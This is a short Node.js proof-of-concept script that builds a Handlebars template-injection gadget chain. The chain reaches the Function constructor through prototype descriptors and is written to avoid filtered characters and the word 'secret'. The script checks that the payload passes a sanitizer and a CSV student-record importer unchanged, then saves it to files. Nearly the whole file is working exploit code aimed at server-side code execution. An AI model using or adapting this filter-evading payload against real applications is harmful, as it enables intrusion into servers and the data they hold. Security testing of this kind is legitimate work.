const { clean } = require('./sanitize.js');
const { parseImport } = require('./import.js');
const fs = require('fs');

// Gadget template, single-quoted strings only => no ", no comma, no <>, no "secret"
const O='name.constructor';
const PAYLOAD_TPL =
  `{{${O}.defineProperty name '0' dCode}}` +
  `{{${O}.defineProperty name 'length' dLen}}` +
  `{{${O}.defineProperty name 'toString' (${O}.getOwnPropertyDescriptor (${O}.getPrototypeOf arr) 'join')}}` +
  `{{#with (${O}.getOwnPropertyDescriptor (${O}.getPrototypeOf ${O}) 'constructor') as |fd|}}` +
  `{{#with (fd.value 'x')}}[[[{{this}}]]]{{/with}}{{/with}}`;

console.log('payload len', PAYLOAD_TPL.length);
for (const bad of ['<','>','"',',','\n','secret']) {
  if (PAYLOAD_TPL.toLowerCase().includes(bad)) console.log('  !! contains forbidden:', JSON.stringify(bad));
}
const csv = `id,name,dob,subject,score\n10099,${PAYLOAD_TPL},2000-01-01,Toan,9\n`;
const cleaned = clean(csv);                     // what sanitizeBody does to the import body
console.log('survives sanitizer identically :', cleaned === csv);
if (cleaned !== csv) {
  console.log('  original:', JSON.stringify(csv.slice(0,200)));
  console.log('  cleaned :', JSON.stringify(cleaned.slice(0,200)));
}
const parsed = parseImport(cleaned, 'mock');
console.log('parseImport errors             :', JSON.stringify(parsed.errors));
console.log('record name === payload        :', parsed.records && parsed.records[0].name === PAYLOAD_TPL);
fs.writeFileSync('payload.txt', PAYLOAD_TPL);
fs.writeFileSync('record.json', JSON.stringify(parsed.records && parsed.records[0], null, 1));
console.log('\n--- payload ---\n' + PAYLOAD_TPL);
